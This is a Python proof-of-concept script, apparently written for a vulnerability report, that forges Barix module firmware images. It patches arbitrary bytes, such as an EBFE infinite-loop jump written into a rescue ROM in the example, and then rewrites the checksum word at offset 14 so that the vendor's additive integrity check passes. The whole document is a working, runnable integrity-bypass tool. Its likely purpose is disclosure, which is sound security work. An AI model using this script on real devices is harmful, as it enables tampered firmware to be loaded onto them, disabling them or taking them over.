"""Forge a Barix module image (B09-13).

Changes payload bytes, then stores the value the vendor's only integrity routine expects:
UNIFULL.SPB 0xAE03 adds the LE16 words of the first 16*word0 bytes of the image and the callers
proceed only when the sum is 0, so the word at +14 must be -(sum of all other words).

usage: python3 -I forge_image.py <vendor_image> <offset_hex> <patch_hex> <out_image>
example (the image used in the report):
  python3 -I forge_image.py <kit>/update_rescue/stream.rom 2a EBFE stream_forged.rom
"""
import hashlib
import struct
import sys
from pathlib import Path

src, off, patch, dst = Path(sys.argv[1]), int(sys.argv[2], 16), bytes.fromhex(sys.argv[3]), Path(sys.argv[4])
b = bytearray(src.read_bytes())
word0 = struct.unpack_from('<H', b, 0)[0]
rng = 16 * word0
b[off:off + len(patch)] = patch
struct.pack_into('<H', b, 14, 0)
checksum = (-sum(struct.unpack_from('<%dH' % (rng // 2), bytes(b[:rng]) + b'\0' * max(0, rng - len(b)), 0))) & 0xffff
struct.pack_into('<H', b, 14, checksum)
dst.write_bytes(b)
print('source     %s sha256 %s (%d bytes)' % (src.name, hashlib.sha256(src.read_bytes()).hexdigest(), len(b)))
print('type tag   %r  version V%02x.%02x  checksum range 16*word0 = %d bytes' % (bytes(b[4:6]).decode('latin1'), b[3], b[2], rng))
print('patched    +0x%x: %s -> %s' % (off, src.read_bytes()[off:off + len(patch)].hex(' '), patch.hex(' ')))
print('checksum   +0x%x: 0x%04x -> 0x%04x' % (14, struct.unpack_from('<H', src.read_bytes(), 14)[0], checksum))
print('forged     %s sha256 %s' % (dst.name, hashlib.sha256(bytes(b)).hexdigest()))
